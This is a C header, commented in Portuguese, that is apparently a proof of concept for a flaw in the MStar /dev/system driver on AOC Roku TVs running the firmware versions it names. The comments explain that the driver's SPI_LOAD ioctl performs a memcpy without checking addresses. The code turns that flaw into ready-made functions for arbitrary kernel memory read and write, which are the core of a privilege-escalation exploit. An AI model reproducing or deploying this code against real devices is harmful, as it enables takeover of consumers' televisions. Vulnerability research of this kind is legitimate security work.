/* aoc_poc.h - PoC do primitivo /dev/system (MStar system) nos AOC 8300X (8308X/8309X),
 * Roku OS 15.3.4.2402/16.0.4.853, kernel 3.10.108-grsec-rt122.
 *
 * /dev/system (major 148, 0666) expoe IOCTL_SYS_SPI_LOAD:
 *   copy_from_user(&spi, arg, sizeof(IO_SYS_SPI_t));
 *   memcpy(spi.u8data, (void *)spi.u32Start, spi.u32Len); // sem access_ok
 *
 * IO_SYS_SPI_t = { u32Start, u32Len, u8data } (12 bytes em ARM32).
 * Com u32Start=kernel e u8data=user -> read arbitrario do kernel.
 * Com u32Start=user e u8data=kernel -> write arbitrario no kernel.
 *
 * Offsets NAO ficam mais fixos aqui: vem de aoc_target.h depois do gating
 * de build/kernel/modelo. Retorno do ioctl e tratado (0 = ok; <0 ou >0 = erro).
 */
#ifndef AOC_POC_H
#define AOC_POC_H

#include <stdint.h>
#include <stddef.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>
#include <errno.h>
#include <sys/ioctl.h>

#define AOC_DEV_SYSTEM      "/dev/system"
#define AOC_IOCTL_SPI_LOAD  _IOWR('S', 0x70, int)
#define AOC_SPI_XFER_MAX    4096U

typedef struct {
    uint32_t u32Start;
    uint32_t u32Len;
    uint8_t *u8data;
} aoc_io_sys_spi_t;

static inline int aoc_open_system(void) {
    int fd = -1;
    for (int i = 0; i < 120; i++) {
        fd = open(AOC_DEV_SYSTEM, O_RDONLY);
        if (fd >= 0) return fd;
        usleep(1000000);
    }
    return -1;
}

/* Retorna 0 somente se o ioctl concluiu a copia (rc==0). */
static inline int aoc_spi_xfer(int fd, uint32_t u32Start, uint32_t dst, uint32_t len) {
    if (fd < 0 || dst == 0 || len == 0 || len > AOC_SPI_XFER_MAX) {
        errno = EINVAL;
        return -1;
    }
    aoc_io_sys_spi_t spi;
    memset(&spi, 0, sizeof(spi));
    spi.u32Start = u32Start;
    spi.u32Len = len;
    spi.u8data = (uint8_t *)(uintptr_t)dst;
    errno = 0;
    int rc = ioctl(fd, AOC_IOCTL_SPI_LOAD, &spi);
    if (rc < 0) return -1;
    if (rc != 0) { /* driver retorna copy_to_user(); >0 = bytes nao copiados */
        errno = EIO;
        return -1;
    }
    return 0;
}

/* Le kernel_addr -> buf (memcpy direto para o ponteiro de usuario). */
static inline int aoc_kread(int fd, uint32_t kernel_addr, void *buf, uint32_t len) {
    if (!buf) { errno = EINVAL; return -1; }
    return aoc_spi_xfer(fd, kernel_addr, (uint32_t)(uintptr_t)buf, len);
}

/* Grava buf (memoria do usuario) -> kernel_addr. */
static inline int aoc_kwrite(int fd, uint32_t kernel_addr, const void *buf, uint32_t len) {
    if (!buf) { errno = EINVAL; return -1; }
    return aoc_spi_xfer(fd, (uint32_t)(uintptr_t)buf, kernel_addr, len);
}

#endif
